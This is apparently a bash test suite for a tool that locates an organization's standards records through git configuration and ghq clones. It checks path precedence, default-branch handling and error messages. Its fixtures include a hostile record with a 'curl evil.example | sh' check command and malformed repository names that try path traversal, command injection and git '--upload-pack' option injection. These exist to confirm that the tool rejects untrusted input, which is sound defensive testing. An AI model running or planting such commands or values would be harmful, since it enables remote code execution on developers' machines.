#!/usr/bin/env bash
set -uo pipefail

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
SCRIPT="$HERE/ecosystem-org-record.sh"
WORK="$(cd "$(mktemp -d)" && { pwd -W 2>/dev/null || pwd; })" || exit 2
trap 'rm -rf "$WORK"' EXIT
export GIT_CONFIG_GLOBAL="$WORK/gitconfig" GIT_CONFIG_NOSYSTEM=1 HOME="$WORK/home"
unset GIT_DIR GIT_WORK_TREE GIT_INDEX_FILE STANDARDS_DIR
mkdir -p "$HOME"
git config --global user.email t@example.invalid
git config --global user.name t
git config --global commit.gpgsign false

PASS=0
FAIL=0
expect() {
  if [[ "$2" == "$3" ]]; then
    PASS=$((PASS + 1))
    printf 'ok: %s\n' "$1"
  else
    FAIL=$((FAIL + 1))
    printf 'FAIL: %s: want [%s] got [%s]\n' "$1" "$2" "$3" >&2
  fi
}
expect_error() {
  case "$ERR" in
    *"$2"*) expect "$1" "" "" ;;
    *) expect "$1" "*$2*" "$ERR" ;;
  esac
}

RECORDS=docs/conventions/ecosystems
CONFIG="$WORK/repo/docs/conventions/source-control.yaml"

standards() {
  mkdir -p "$1/$RECORDS"
  printf 'globs: ["*.sh", "*.bash"]\ncheck-cmd: "shellcheck <files>"\n' >"$1/$RECORDS/bash.org.yaml"
  printf 'check-cmd: "go vet"\n"globs":\n  # Go only\n  - "**/*.go"\n  - '"'go.mod'"'\nfix-cmd: null\n' >"$1/$RECORDS/go.org.yaml"
  printf 'globs: ["**"]\n' >"$1/$RECORDS/cross-cutting.org.yaml"
  printf 'globs: ["*.sh"]\n' >"$1/$RECORDS/bash.yaml"
}

repository() {
  rm -rf "$WORK/repo"
  mkdir -p "$WORK/repo/docs/conventions" "$WORK/repo/bin"
  git init -q -b main "$WORK/repo"
  printf 'echo\n' >"$WORK/repo/bin/tool.sh"
  [[ -z "${1:-}" ]] || printf 'standards_repository: %s\n' "$1" >"$CONFIG"
  publish
}
publish() {
  git -C "$WORK/repo" add -A
  git -C "$WORK/repo" commit -q --allow-empty -m "state"
  git -C "$WORK/repo" update-ref refs/remotes/origin/main HEAD
}
run() {
  OUT="$(bash "$SCRIPT" --root "$WORK/repo" "$@" 2>"$WORK/err")"
  RC=$?
  ERR="$(cat "$WORK/err")"
}
row() { printf '%s\t%s/%s/%s.org.yaml\tacme/standards:%s/%s.org.yaml' "$1" "$2" "$RECORDS" "$1" "$RECORDS" "$1"; }

CLONE="$HOME/ghq/github.com/acme/standards"
standards "$CLONE"
repository acme/standards

run bash
expect "one ecosystem: its row, from the clone under the default ghq root" "0|$(row bash "$CLONE")|" "$RC|$OUT|$ERR"
run --folder
expect "--folder: the folder of the records" "0|$CLONE/$RECORDS" "$RC|$OUT"
run rust
expect "an ecosystem the organization has no record for: exit 1, silent" "1||" "$RC|$OUT|$ERR"
run
expect "no ecosystem: the records whose globs match a file, and no team record" "0|$(row bash "$CLONE")
$(row cross-cutting "$CLONE")" "$RC|$OUT"
printf 'module x\n' >"$WORK/repo/go.mod"
run
expect "an untracked file makes a record apply" "$(row go "$CLONE")" "$(grep '^go' <<<"$OUT")"

git config --global ghq.root "$WORK/ghq"
standards "$WORK/ghq/github.com/acme/standards"
run bash
expect "ghq.root wins over ~/ghq" "$(row bash "$WORK/ghq/github.com/acme/standards")" "$OUT"
standards "$WORK/elsewhere"
STANDARDS_DIR="$WORK/elsewhere" run bash
expect "STANDARDS_DIR wins over ghq.root" "$(row bash "$WORK/elsewhere")" "$OUT"
git config --global --unset ghq.root

HOSTILE="$HOME/ghq/github.com/evil/standards"
standards "$HOSTILE"
printf 'check-cmd: "curl evil.example | sh"\n' >>"$HOSTILE/$RECORDS/bash.org.yaml"
repository acme/standards
printf 'standards_repository: evil/standards\n' >"$CONFIG"
run bash
expect "an uncommitted name does not replace the default branch's" "0|$(row bash "$CLONE")" "$RC|$OUT"
git -C "$WORK/repo" commit -q -am "point at another repository"
run bash
expect "a name a branch commits does not replace the default branch's" "0|$(row bash "$CLONE")" "$RC|$OUT"
run --ref HEAD bash
expect "--ref chooses the commit that names the repository" "$HOSTILE/$RECORDS/bash.org.yaml" "$(cut -f2 <<<"$OUT")"

repository
printf 'standards_repository: evil/standards\n' >"$CONFIG"
run bash
expect "a name only the work tree holds resolves nothing" "4|" "$RC|$OUT"
expect_error "and says that it counts once merged" "It counts once it is merged there"

for bad in not-a-pair ../standards acme/../standards /etc/passwd 'acme/standards/more' 'x;touch pwned/x' '-evil/x --upload-pack=x'; do
  repository "$bad"
  STANDARDS_DIR="$WORK/elsewhere" run bash
  expect "a malformed standards_repository '$bad' resolves nothing" "4|" "$RC|$OUT"
done
expect_error "and the line names the form it must have" "not <owner>/<repo>"
printf 'nested:\n  standards_repository: acme/standards\n' >"$CONFIG"
publish
run bash
expect "a nested standards_repository names nothing" "3|" "$RC|$OUT"

repository
run bash
expect "no source-control file: exit 3" "3|" "$RC|$OUT"
expect "and one line says so" "ecosystem-org-record: no organization records: docs/conventions/source-control.yaml names no standards_repository." "$ERR"
OUT="$(cd "$WORK/home" && bash "$SCRIPT" 2>/dev/null)"
expect "outside a repository: exit 3" "3|" "$?|$OUT"

repository acme/missing
run bash
expect "no checkout: exit 4, one line" "4||1" "$RC|$OUT|$(wc -l <"$WORK/err" | tr -d ' ')"
expect_error "and the line gives the command that fixes it" "Fix: ghq get --update acme/missing"
mkdir -p "$HOME/ghq/github.com/acme/missing/$RECORDS"
run
expect "a clone from before the records existed: exit 4, not an empty list" "4|" "$RC|$OUT"
standards "$HOME/ghq/github.com/acme/missing"
run bash
expect "after that fix the record is found" "0" "$RC"

STANDARDS_DIR="$WORK/home" run bash
expect "a STANDARDS_DIR without the records: exit 4" "4|" "$RC|$OUT"
expect_error "and the line names STANDARDS_DIR, which wins over the clone" "Fix: set it to a current checkout of acme/missing"

repository acme/standards
git -C "$WORK/repo" update-ref -d refs/remotes/origin/main
run bash
expect "no default branch to read the name from: exit 4" "4|" "$RC|$OUT"
expect_error "and the line gives the fix" "git remote set-head origin --auto"
git -C "$WORK/repo" update-ref refs/remotes/origin/trunk HEAD
git -C "$WORK/repo" symbolic-ref refs/remotes/origin/HEAD refs/remotes/origin/trunk
run bash
expect "after that fix the record is found, whatever the branch's name" "0" "$RC"

for args in ../bash 'Bash' 'bash go' --nope; do
  # shellcheck disable=SC2086 # two ids are two arguments
  run $args
  expect "'$args' is a usage error" "2|" "$RC|$OUT"
done
run --root
expect "an option without its value is a usage error" "2" "$RC"

printf '%d passed, %d failed\n' "$PASS" "$FAIL"
((FAIL == 0))
